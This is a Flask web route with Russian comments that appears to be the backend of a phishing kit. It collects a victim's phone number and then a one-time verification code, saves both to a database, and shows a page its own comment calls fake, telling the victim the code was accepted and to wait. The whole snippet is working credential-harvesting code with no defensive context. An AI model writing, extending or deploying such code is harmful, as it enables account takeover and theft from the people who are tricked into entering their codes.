@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone", "")
    code_val = request.form.get("code", "")
    
    # Если код пустой — значит, ввели только номер. Показываем страницу с кодом.
    if code_val == "" or code_val is None:
        return app.send_static_file("code.html")
    
    # Если код введен — сохраняем в базу
    c = db()
    c.execute("INSERT INTO v (phone, code, ts) VALUES (?,?,?)", (phone, code_val, str(datetime.datetime.now())))
    c.commit()
    c.close()
    
    # Показываем фейковую страницу успеха или редирект
    return "<h3 style='text-align:center; font-family:sans-serif;'>Код принят. Ожидайте...</h3>"
